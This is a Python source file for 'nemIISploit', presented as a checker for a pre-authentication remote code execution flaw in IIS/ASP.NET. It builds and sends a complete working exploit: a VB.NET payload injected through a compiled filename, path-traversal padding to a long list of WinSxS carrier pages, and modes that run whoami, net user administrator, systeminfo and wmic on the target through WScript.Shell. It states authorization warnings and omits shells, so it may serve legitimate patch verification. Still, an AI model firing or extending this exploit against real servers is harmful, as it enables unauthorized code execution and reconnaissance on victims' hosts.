#!/usr/bin/env python3
# -*- coding: utf-8 -*-
r"""
nemIISploit (command line: nemi) - NemesIIS (CVE-2026-142748) remote
vulnerability checker.

NemesIIS is a pre-authentication remote code execution vulnerability in Microsoft
IIS + ASP.NET Framework (not ASP.NET Core). Microsoft released fixes on
2026-12-08 (December 2026 Patch Tuesday).

This tool checks whether a target is still exploitable by sending the public
one-shot PoC published by Searchlight Cyber. Payload modes are defined in the
PAYLOADS registry (one entry per mode):

  marker       - sets X-Marker to a random nonce and ends the response
                 (default; proves RCE without running anything).
  exec-proof   - sets X-Marker to "<nonce>:<WindowsIdentity...Name>", i.e. the
                 identity string whoami.exe would print. No process is spawned.
  whoami, hostname, ipconfig, net-user, net-user-admin, systeminfo, hotfix
               - execute a fixed, read-only command through
                 WScript.Shell.Exec and put its first output line in X-Marker
                 as "<nonce>:<output>". No command is accepted from the user,
                 no file is written, and there is no shell or network callback.

Payload encoding: ":" separates the nonce from the proof output and "&"
concatenates, because "|" and "+" anywhere in the request path break the
exploit on real targets (legacy path check), and "\", "/", "?", "*" are
rejected by ASP.NET request validation. The decoded VB payload must also stay
under ~254 characters: it is used as an #ExternalSource filename, and longer
payloads make the compile fail.

Reliability features: non-marker modes probe each carrier with the exact
marker PoC first and send the proof only to a carrier that returned the marker,
so a blocked proof command (WSH/AppLocker/PowerShell policy) can never produce
a false NOT_VULNERABLE. --body-marker additionally writes the marker/proof
value into the response body, surviving proxies that strip X-Marker.

The tool intentionally does NOT implement arbitrary command execution, reverse
shells, file writes, or persistence. If you need post-exploitation, that is a
separate authorization and tooling decision.

IMPORTANT: Only run this against systems you are explicitly authorized to test.
"""

from __future__ import annotations

import argparse
import http.client
import json
import re
import secrets
import ssl
import sys
import time
import urllib.parse
from dataclasses import dataclass
from datetime import datetime, timezone
from urllib.parse import urlsplit

TOOL = "nemi"           # command-line name
NAME = "nemIISploit"    # tool/project name
VERSION = "1.0"
CVE = "CVE-2026-142748"

OPEN = "\u201c"   # left double quotation mark, used as a VB string delimiter
CLOSE = "\u201d"  # right double quotation mark
LS = "\u2028"     # line separator, used as a VB line terminator


def _clean_identity(value: str) -> str:
    """Strip CR artifacts from a proof value read out of X-Marker/body.

    Lines taken from StdOut via ReadAll keep their trailing CR, which the
    response layer percent-encodes as %0d (wmic even emits %0d%0d). Only a
    trailing run is stripped so output that legitimately contains the
    sequence stays intact.
    """
    value = re.sub(r"(?:%0d)+\s*$", "", value, flags=re.IGNORECASE)
    return value.rstrip("\r\n").rstrip()

DEFAULT_DEPTH = 8
# Auto-depth (default "point and fire" strategy): every carrier is probed at
# the published depth 8 first. If nothing responds (all 404) or every request
# is bounced before ASP.NET sees it (uniform 400 without ASP.NET headers),
# the sweep escalates through these ladders - larger depths first when the
# app may simply live deeper, shortest first when an intermediary may be
# enforcing a URL-length limit.
AUTO_DEPTHS_ESCALATE_404 = (12, 16, 20, 6, 4, 3)
AUTO_DEPTHS_ESCALATE_400 = (3, 4, 6, 12, 16, 20)

DIAGNOSIS_TEXT = {
    "patched-signature": (
        "responses match the December 2026 .NET Framework update signature "
        "(patched host)."
    ),
    "aspnet-rejected": (
        "ASP.NET rejected the exploit request before it could execute; this is "
        "not the known patched signature - verify the patch level on the host."
    ),
    "rejected-before-aspnet": (
        "the exploit requests were rejected before reaching the ASP.NET "
        "application (WAF, reverse proxy, API gateway, or IIS-level filtering) - "
        "not evidence of patching."
    ),
    "url-length-limit": (
        "a URL-length limit at an intermediary is blocking the exploit request."
    ),
    "no-app-at-path": (
        "nothing responded at the tested path - check the target URL or --prefix."
    ),
}
# Decoded VB payload ceiling. The payload becomes the #ExternalSource
# filename; on real targets the compile fails once the decoded component
# exceeds ~254 characters, so anything longer can never land.
MAX_COMPONENT = 254
MAX_BODY = 1 << 20
MARKER_RE = re.compile(r"^[A-Za-z0-9_-]{12}$")
COMPONENT_RE = re.compile(r"^[A-Za-z0-9_.-]{1,180}$")
UA = (
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 "
    "(KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36 nemIISploit/1.0"
)

# WinSxS components known to contain the DCS-compressed default.aspx carrier.
# Union of the public corpora published with the Searchlight/VulnCheck research
# and public NemesIIS scanners, ordered roughly newest/most-common first.
WINSXS_ALL = (
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15920.100_none_e62aa92153a1f37b",
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15912.0_none_f151494915932ca3",
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15920.100_none_9e7d724a3f25ca75",
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15912.0_none_a9a412720117039d",
    "arm64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15912.0_none_a9a411d0011704e1",
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15840.3_none_ef68d661186ea5c4",
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15806.0_none_ef6ed2fb18694515",
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15744.161_none_e43af07bbe6f8f08",
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15744.551_none_e43af837be6f8353",
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15552.17062_none_5c076eac410995cb",
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.14928.17072_none_54c0ce049c17eb90",
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.14320.17035_none_b49003d23d027f4f",
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.10608.17020_none_6659cc18553657c6",
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9696.16561_none_22a60268a7161780",
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9680.16462_none_2197a952a8096c9d",
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9664.16426_none_1d363a66af05244f",
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9648.17035_none_18da414ab5fbd672",
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9632.17020_none_17cb7076b6ef78c3",
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9296.16561_none_01eacd562be8b2fc",
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9280.16462_none_00dc74402cdc0819",
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9264.16426_none_fc7b055433d7bfcb",
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9248.17035_none_f81f0c383ace71ee",
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9232.17020_none_f7103b643bc2143f",
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.14305.0_none_fcbb17e70d035e22",
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15713.0_none_ed855a5f1b45acc8",
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15713.0_none_a5d8238806c983c2",
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.14305.0_none_b50de10ff887351c",
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15806.0_none_a7c19c2403ed1c0f",
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15840.3_none_a7bb9f8a03f27cbe",
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15744.161_none_9c8db9a4a9f36602",
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15552.17062_none_145a37d52c8d6cc5",
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.14928.17072_none_0d13972d879bc28a",
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.14320.17035_none_6ce2ccfb28865649",
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.10608.17020_none_1eac954140ba2ec0",
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9696.16561_none_daf8cb919299ee7a",
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9680.16462_none_d9ea727b938d4397",
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9664.16426_none_d589038f9a88fb49",
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9648.17035_none_d12d0a73a17fad6c",
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9632.17020_none_d01e399fa2734fbd",
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9296.16561_none_ba3d967f176c89f6",
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9280.16462_none_b92f3d69185fdf13",
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9264.16426_none_b4cdce7d1f5b96c5",
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9248.17035_none_b071d561265248e8",
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9232.17020_none_af63048d2745eb39",
    "arm64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15920.100_none_9e7d71a83f25cbb9",
    "arm64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15840.3_none_a7bb9ee803f27e02",
    "amd64_netfx-aspnet_webadmin_b03f5f7f11d50a3a_10.0.19041.1_none_59161a44c108e994",
    "amd64_netfx-aspnet_webadmin_b03f5f7f11d50a3a_10.0.14393.0_none_4f2e7db4d0385808",
    "x86_netfx-aspnet_webadmin_b03f5f7f11d50a3a_10.0.19041.1_none_a0c3511bd585129a",
    "x86_netfx-aspnet_webadmin_b03f5f7f11d50a3a_10.0.14393.0_none_96dbb48be4b4810e",
    "x86_netfx-aspnet_webadmin_b03f5f7f11d50a3a_6.3.9600.16384_none_fae7ec4908907629",
)

# A prioritized subset: recent x86/amd64 builds plus the older 10.0.x and
# 4.0.9xxx carriers. Use --paths all for the full corpus.
WINSXS_COMMON = (
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15920.100_none_e62aa92153a1f37b",
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15912.0_none_f151494915932ca3",
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15840.3_none_ef68d661186ea5c4",
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15806.0_none_ef6ed2fb18694515",
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15744.161_none_e43af07bbe6f8f08",
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15744.551_none_e43af837be6f8353",
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15552.17062_none_5c076eac410995cb",
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.14928.17072_none_54c0ce049c17eb90",
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.14320.17035_none_b49003d23d027f4f",
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.14305.0_none_fcbb17e70d035e22",
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15713.0_none_ed855a5f1b45acc8",
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15920.100_none_9e7d724a3f25ca75",
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15912.0_none_a9a412720117039d",
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15840.3_none_a7bb9f8a03f27cbe",
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15806.0_none_a7c19c2403ed1c0f",
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15744.161_none_9c8db9a4a9f36602",
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15552.17062_none_145a37d52c8d6cc5",
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.14928.17072_none_0d13972d879bc28a",
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.14320.17035_none_6ce2ccfb28865649",
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.14305.0_none_b50de10ff887351c",
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15713.0_none_a5d8238806c983c2",
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.10608.17020_none_6659cc18553657c6",
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9696.16561_none_22a60268a7161780",
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.10608.17020_none_1eac954140ba2ec0",
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9696.16561_none_daf8cb919299ee7a",
    "x86_netfx-aspnet_webadmin_b03f5f7f11d50a3a_10.0.19041.1_none_a0c3511bd585129a",
    "x86_netfx-aspnet_webadmin_b03f5f7f11d50a3a_10.0.14393.0_none_96dbb48be4b4810e",
    "x86_netfx-aspnet_webadmin_b03f5f7f11d50a3a_6.3.9600.16384_none_fae7ec4908907629",
    "amd64_netfx-aspnet_webadmin_b03f5f7f11d50a3a_10.0.19041.1_none_59161a44c108e994",
    "amd64_netfx-aspnet_webadmin_b03f5f7f11d50a3a_10.0.14393.0_none_4f2e7db4d0385808",
)

# Microsoft Security Update Guide / CVRF data for CVE-2026-142748 (2026-Dec).
PATCHES = [
    ("KB5138063", "2.0.50727.9192",
     [".NET Framework 3.5 on Windows 11 26H1"]),
    ("KB5134786", "2.0.50727.8990 AND 4.7.4152.0",
     [".NET Framework 3.5 AND 4.6.2/4.7/4.7.1/4.7.2 on Windows 10 1607",
      ".NET Framework 3.5 AND 4.6.2/4.7/4.7.1/4.7.2 on Windows Server 2016"]),
    ("KB5137290", "2.0.50727.9077 AND 4.7.4152.0",
     [".NET Framework 3.5 AND 4.6.2/4.7/4.7.1/4.7.2 on Windows Server 2019",
      ".NET Framework 3.5 AND 4.7.2 on Windows 10 1809"]),
    ("KB5137289", "2.0.50727.9077 AND 4.8.4813.0",
     [".NET Framework 3.5 AND 4.8 on Windows 10 1809",
      ".NET Framework 3.5 AND 4.8 on Windows Server 2019"]),
    ("KB5137288", "2.0.50727.9192 AND 4.8.4813.0",
     [".NET Framework 3.5 AND 4.8 on Windows 10 21H2",
      ".NET Framework 3.5 AND 4.8 on Windows 10 22H2"]),
    ("KB5137287", "2.0.50727.9192 AND 4.8.4813.0",
     [".NET Framework 3.5 AND 4.8 on Windows Server 2022"]),
    ("KB5137285", "2.0.50727.9192 AND 4.8.9366.0",
     [".NET Framework 3.5 AND 4.8.1 on Windows 10 21H2",
      ".NET Framework 3.5 AND 4.8.1 on Windows 10 22H2"]),
    ("KB5137282", "2.0.50727.9192 AND 4.8.9366.0",
     [".NET Framework 3.5 AND 4.8.1 on Windows 11 24H2",
      ".NET Framework 3.5 AND 4.8.1 on Windows 11 25H2",
      ".NET Framework 3.5 AND 4.8.1 on Windows Server 2025"]),
    ("KB5137299", "2.0.50727.9192 AND 4.8.10011.0",
     [".NET Framework 3.5 AND 4.8.1 on Windows 11 26H2"]),
    ("KB5137284", "2.0.50727.9192 AND 4.8.9366.0",
     [".NET Framework 3.5 AND 4.8.1 on Windows Server 2022"]),
    ("KB5137295", "4.8.4813.0",
     [".NET Framework 4.8 on Windows 10 1607",
      ".NET Framework 4.8 on Windows Server 2016"]),
    ("KB5137297", "4.8.9366.0",
     [".NET Framework 4.8.1 on Windows 11 26H1"]),
]


class CheckError(Exception):
    """Operational error while talking to a target."""


@dataclass(frozen=True)
class Payload:
    """One payload mode: fixed command, VB generation, and response matching.

    This is the single source of truth for what gets executed and how a hit is
    recognized. Request padding/assembly is mode-independent and lives in
    build_path()/_pad_request().
    """

    mode: str
    label: str
    command: str | None = None
    proof: str | None = None
    identity_output: bool = False
    identity_label: str = "Execution context"
    skip_blank: bool = False

    # Separator between the nonce and the proof output inside X-Marker.
    # "|" cannot be used: on real targets a "|" or "+" anywhere in the
    # request path breaks the exploit (legacy path check), while "\", "/",
    # "?" and "*" are rejected by ASP.NET request validation. ":" and "&"
    # are safe in every tested configuration.
    SEP = ":"
    # StdOut access. Some commands (ipconfig, systeminfo, net user, wmic)
    # print a blank first line, so the first informative line is index 1 of
    # ReadAll split on vbLf. The trailing CR shows up percent-encoded
    # (%0d) in X-Marker and is stripped by _clean_identity().
    PLAIN_READ = ".StdOut.ReadLine"
    SKIP_READ = ".StdOut.ReadAll.Split(vbLf)(1)"

    def component(self, marker: str, max_component: int = MAX_COMPONENT,
                  body_marker: bool = False) -> str:
        """Return the decoded VB payload injected through the filename.

        With body_marker=True the proof value is written into the response
        body (r.Write) instead of X-Marker, so the check still works behind
        proxies that strip custom response headers. The body starts with a
        fullwidth quote, which can never appear in an echoed request URL.
        """
        if self.command is None and not self.identity_output:
            lines = self._marker_lines(marker, body_marker)
        else:
            lines = self._proof_lines(marker, body_marker)
        component = (
            ":" + CLOSE + ",1)" + LS + "#If P=0" + LS + "End Sub" + LS
            + "Shared Sub New" + LS + LS.join(lines) + LS + "End Sub" + LS
            + "Sub R(__ctrl)" + LS + "#Const P=1" + LS + "#EndIf" + LS + "'"
        )
        if len(component) > max_component:
            raise CheckError(
                f"payload too long ({len(component)} chars > {max_component}); "
                "the payload is used as an #ExternalSource filename and the "
                "compile fails above ~254 characters"
            )
        return component

    def _marker_lines(self, marker: str, body_marker: bool = False) -> list[str]:
        lines = [
            "Dim r=HttpContext.Current.Response",
            "r.Headers(" + OPEN + "X-Marker" + CLOSE + ")=" + OPEN + marker + CLOSE,
        ]
        if body_marker:
            # The body gets an ASCII quote prefix via Chr(34): the request URL
            # percent-encodes every quote (fullwidth ones as %E2%80%9C), so an
            # error page that echoes the request target can never produce
            # this exact sequence and false-positive the check.
            lines.append(
                "r.Write(Chr(34)&" + OPEN + marker + CLOSE + ")"
            )
        lines.append("r.End")
        return lines

    def _proof_value(self, marker: str) -> str:
        """VB expression for "<nonce>:<proof output>" (no quotes around it)."""
        head = OPEN + marker + self.SEP + CLOSE
        if self.command is not None:
            read = self.SKIP_READ if self.skip_blank else self.PLAIN_READ
            return (head + "&CreateObject(" + OPEN + "WScript.Shell" + CLOSE
                    + ").Exec(" + OPEN + self.command + CLOSE + ")" + read)
        return head + "&System.Security.Principal.WindowsIdentity.GetCurrent().Name"

    def _proof_lines(self, marker: str, body_marker: bool = False) -> list[str]:
        value = self._proof_value(marker)
        if body_marker:
            # Body-only proof (shortest form): the value goes to r.Write and
            # is prefixed with an ASCII quote (Chr(34)) so an error page that
            # echoes the request URL can never match it (the URL
            # percent-encodes every quote, fullwidth ones as %E2%80%9C).
            return [
                "Dim r=HttpContext.Current.Response:Dim v=" + value
                + ":r.Write(Chr(34)&v):r.End"
            ]
        return [
            "Dim r=HttpContext.Current.Response:r.Headers("
            + OPEN + "X-Marker" + CLOSE + ")=" + value + ":r.End"
        ]

    def matches(self, marker_header: str | None, marker: str) -> bool:
        """Does an X-Marker value constitute a hit for this payload?"""
        if not marker_header:
            return False
        if self.identity_output:
            return marker_header.startswith(marker + self.SEP)
        return marker_header == marker

    def identity(self, marker_header: str | None, marker: str) -> str | None:
        """Extract the proof output from a matching X-Marker value."""
        if self.identity_output and self.matches(marker_header, marker):
            return _clean_identity(marker_header[len(marker) + 1:])
        return None

    def body_matches(self, body_text: str | None, marker: str) -> bool:
        """Does the response body carry the marker written by --body-marker?

        Both payload forms write an ASCII quote (Chr(34)) before the nonce.
        The request URL percent-encodes every quote (fullwidth ones as
        %E2%80%9C), so an error page that echoes the request target back can
        never produce this exact sequence and false-positive the check.
        """
        if not body_text:
            return False
        if self.identity_output:
            return ('"' + marker + self.SEP) in body_text
        return ('"' + marker) in body_text

    def body_identity(self, body_text: str | None, marker: str) -> str | None:
        """Extract the proof output from a body written by --body-marker."""
        if not self.identity_output or not body_text:
            return None
        needle = '"' + marker + self.SEP
        idx = body_text.find(needle)
        if idx < 0:
            return None
        rest = body_text[idx + len(needle):]
        lines = rest.splitlines()
        line = (lines[0] if lines else rest).strip()
        return _clean_identity(line) or None

    def hit_reason(self) -> str:
        if self.command is not None:
            proof = self.proof or self.command
            return (
                "X-Marker response header carried the output of "
                f"{proof}, confirming command execution in the "
                "ASP.NET worker process."
            )
        if self.identity_output:
            return (
                "X-Marker response header carried the whoami-equivalent "
                "execution context."
            )
        return (
            "X-Marker response header was returned, confirming that the "
            "injected VB.NET code executed in the ASP.NET worker process."
        )


# Single source of truth for every proof mode. Commands are fixed here; no
# command is ever accepted from the user. Add new read-only proofs to this table.
#
# Command constraints on real targets (all verified against a vulnerable
# Windows Server 2019 box): the request path must not contain "|", "+", "\",
# "/" or "?" (legacy path check / ASP.NET request validation), and the
# decoded payload must stay under ~254 characters, so only short relative
# commands (System32 is on the app-pool PATH) fit. Absolute-path variants
# and PowerShell pipelines cannot be expressed within those limits.
PAYLOADS: dict[str, Payload] = {
    "marker": Payload("marker", "marker-only"),
    "exec-proof": Payload(
        "exec-proof", "exec-proof (whoami-equivalent identity)",
        identity_output=True, identity_label="Execution context",
    ),
    "whoami": Payload(
        "whoami", "whoami.exe (command execution proof)",
        command="whoami.exe", proof="whoami.exe", identity_output=True,
        identity_label="whoami.exe output",
    ),
    "hostname": Payload(
        "hostname", "hostname.exe (command execution proof)",
        command="hostname.exe", proof="hostname.exe", identity_output=True,
        identity_label="hostname.exe output",
    ),
    "ipconfig": Payload(
        "ipconfig", "ipconfig.exe (command execution proof)",
        command="ipconfig.exe", proof="ipconfig.exe", identity_output=True,
        identity_label="ipconfig.exe output", skip_blank=True,
    ),
    "net-user": Payload(
        "net-user", "net user (command execution proof)",
        command="net user", proof="net user", identity_output=True,
        identity_label="net user output", skip_blank=True,
    ),
    "net-user-admin": Payload(
        "net-user-admin", "net user administrator (command execution proof)",
        command="net user administrator", proof="net user administrator",
        identity_output=True, identity_label="administrator account output",
    ),
    "systeminfo": Payload(
        "systeminfo", "systeminfo.exe (command execution proof)",
        command="systeminfo.exe", proof="systeminfo.exe", identity_output=True,
        identity_label="systeminfo.exe output", skip_blank=True,
    ),
    "hotfix": Payload(
        "hotfix", "installed hotfix list (wmic qfe, read-only)",
        command="wmic qfe get HotFixID", proof="wmic qfe get HotFixID",
        identity_output=True, identity_label="first listed hotfix",
        skip_blank=True,
    ),
}


PROOF_CHOICES = (
    "marker", "identity", "whoami", "hostname", "ipconfig", "net-user",
    "net-user-admin", "systeminfo", "hotfix",
)


def get_payload(mode: str) -> Payload:
    """Look up a payload mode in the registry."""
    try:
        return PAYLOADS[mode]
    except KeyError:
        raise CheckError(f"unknown payload mode: {mode!r}") from None


def build_component(marker: str, mode: str = "marker",
                    max_component: int = MAX_COMPONENT,
                    body_marker: bool = False) -> str:
    """Build the VB.NET payload injected through the #ExternalSource filename."""
    return get_payload(mode).component(marker, max_component, body_marker)


def _pad_request(component: str, winsxs: str, depth: int, prefix: str) -> str:
    """Wrap the VB payload in the traversal/padding structure."""
    if not COMPONENT_RE.match(winsxs):
        raise CheckError(f"invalid WinSxS component name: {winsxs!r}")
    if not 3 <= depth <= 40:
        raise CheckError("depth must be between 3 and 40")

    quoted = urllib.parse.quote(component, safe=",()':=")
    parent_count = depth + 6
    triples = "/".join(["..."] * depth)
    promoted = "\\.." * parent_count
    path = (
        f"/(X(A))/{quoted}/{triples}/Windows/WinSxS/{winsxs}/default.aspx/"
        + "s" * (parent_count * 3)
        + "/..?" + promoted + "?x"
    )
    prefix = prefix.strip("/")
    if prefix:
        path = "/" + prefix + path
    return path


def build_path(marker: str, winsxs: str, depth: int = DEFAULT_DEPTH,
               prefix: str = "", mode: str = "marker",
               max_component: int = MAX_COMPONENT,
               body_marker: bool = False) -> str:
    """Build the exact request-target for the NemesIIS check.

    This is the single entry point for command selection and padding: the
    payload comes from the PAYLOADS registry, then _pad_request() applies the
    depth-scaled traversal structure. The depth=8 marker form reproduces the
    published PoC byte-for-byte.
    """
    component = build_component(marker, mode, max_component, body_marker)
    return _pad_request(component, winsxs, depth, prefix)


def short_winsxs(component: str) -> str:
    match = re.match(
        r"([a-z0-9]+)_netfx-?aspnet_webadmin_b03f5f7f11d50a3a_([0-9.]+)_none_([a-f0-9]+)",
        component,
    )
    if match:
        arch, version, digest = match.groups()
        return f"{arch}_..._{version}_...{digest[:8]}"
    return component


def _host_header(parts) -> str:
    host = parts.hostname or ""
    if ":" in host and not host.startswith("["):
        host = f"[{host}]"
    port = parts.port
    default = 443 if parts.scheme == "https" else 80
    if port is not None and port != default:
        host = f"{host}:{port}"
    return host


def http_request(url: str, path: str, timeout: float, insecure: bool = False,
                 retries: int = 0, host_header: str | None = None) -> dict:
    """Send a raw HTTP request, preserving the request-target byte-for-byte.

    Connection-level errors (refused, reset, timeout, TLS) are retried up to
    `retries` times with linear backoff; HTTP error statuses are responses,
    not errors, and are returned as-is. `host_header` overrides the Host
    header for virtual-host routing behind proxies/CDNs (TLS SNI still uses
    the URL hostname).
    """
    parts = urlsplit(url)
    if parts.scheme not in ("http", "https"):
        raise CheckError(f"unsupported URL scheme: {parts.scheme!r}")
    if not parts.hostname:
        raise CheckError(f"could not parse host from {url!r}")

    host = parts.hostname
    port = parts.port or (443 if parts.scheme == "https" else 80)

    context = None
    if parts.scheme == "https":
        context = ssl.create_default_context()
        if insecure:
            context.check_hostname = False
            context.verify_mode = ssl.CERT_NONE

    attempts = max(1, retries + 1)
    last_exc: Exception | None = None
    for attempt in range(attempts):
        if parts.scheme == "https":
            conn = http.client.HTTPSConnection(host, port, timeout=timeout, context=context)
        else:
            conn = http.client.HTTPConnection(host, port, timeout=timeout)
        try:
            conn.connect()
            conn.putrequest("GET", path, skip_host=True, skip_accept_encoding=True)
            conn.putheader("Host", host_header or _host_header(parts))
            conn.putheader("User-Agent", UA)
            conn.putheader("Accept", "*/*")
            conn.putheader("Accept-Encoding", "identity")
            conn.putheader("Cache-Control", "no-cache")
            conn.putheader("Connection", "close")
            conn.endheaders()

            resp = conn.getresponse()
            headers: dict[str, str] = {}
            for key, value in resp.getheaders():
                headers[key.lower()] = value

            chunks = []
            remaining = MAX_BODY
            while remaining > 0:
                chunk = resp.read(min(65536, remaining))
                if not chunk:
                    break
                chunks.append(chunk)
                remaining -= len(chunk)

            return {
                "status": resp.status,
                "reason": resp.reason,
                "headers": headers,
                "body": b"".join(chunks),
            }
        except (OSError, http.client.HTTPException) as exc:
            last_exc = exc
            if attempt + 1 < attempts:
                time.sleep(min(0.5 * (attempt + 1), 2.0))
        finally:
            conn.close()

    raise CheckError(f"request failed after {attempts} attempt(s): {last_exc}")


def baseline_request(url: str, prefix: str, timeout: float, insecure: bool,
                     retries: int = 0, host_header: str | None = None) -> dict:
    prefix = prefix.strip("/")
    path = "/" + (prefix + "/" if prefix else "")
    return http_request(url, path, timeout, insecure, retries, host_header)


def sanitize_headers(headers: dict[str, str]) -> dict[str, str]:
    """Redact credentials/session material before it reaches reports."""
    return {
        key: ("<redacted>" if key in ("set-cookie", "authorization") else value)
        for key, value in headers.items()
    }


def detect_aspnet(responses: list[dict | None]) -> tuple[bool, str | None]:
    for resp in responses:
        if not resp:
            continue
        headers = resp["headers"]
        version = headers.get("x-aspnet-version")
        if version:
            return True, version
        if headers.get("x-powered-by", "").lower() == "asp.net":
            return True, None
    return False, None


def marker_matches(mode: str, marker_header: str | None, marker: str) -> bool:
    """Does the X-Marker value constitute a hit for this payload mode?"""
    return get_payload(mode).matches(marker_header, marker)


def classify(resp: dict, marker_header: str | None, marker: str,
             mode: str, body_marker: bool = False) -> tuple[str, str, str | None]:
    payload = get_payload(mode)
    status = resp["status"]
    if marker_header:
        if payload.matches(marker_header, marker):
            return (
                "VULNERABLE",
                payload.hit_reason(),
                payload.identity(marker_header, marker),
            )
        return (
            "INCONCLUSIVE",
            f"an X-Marker header was returned with an unexpected value "
            f"({marker_header!r}); another scanner or proxy may be interfering.",
            None,
        )
    if body_marker:
        body_text = resp.get("body", b"").decode("utf-8", "replace")
        if payload.body_matches(body_text, marker):
            identity = payload.body_identity(body_text, marker)
            reason = (
                "the response body carried the nonce marker"
                + (f" and the {payload.identity_label}" if identity else "")
                + ", confirming that the injected VB.NET code executed in the "
                "ASP.NET worker process. The X-Marker header was absent (a proxy "
                "may have stripped it); the body marker acted as the oracle."
            )
            return "VULNERABLE", reason, identity
    if status in (403, 429):
        return (
            "INCONCLUSIVE",
            f"HTTP {status} - the request was likely blocked by a WAF, reverse "
            "proxy, or rate limiter. This is not evidence of patching.",
            None,
        )
    if 500 <= status < 600:
        return (
            "INCONCLUSIVE",
            f"HTTP {status} - the server errored while handling the exploit "
            "request. On a vulnerable host this happens when the exact same "
            "payload was already compiled once in the current app-pool "
            "lifetime (each unique payload compiles once); re-run to draw a "
            "fresh marker. It is not evidence of patching.",
            None,
        )
    return (
        "NOT_VULNERABLE",
        f"HTTP {status} with no marker header. The exploit chain did not execute. "
        "This is consistent with a patched server, an applied mitigation, a WAF "
        "that returned a deceptive response, or a path/depth mismatch.",
        None,
    )


def fmt_headers(headers: dict[str, str], keys: tuple[str, ...]) -> str:
    parts = []
    for key in keys:
        if key in headers:
            parts.append(f"{key}: {headers[key]}")
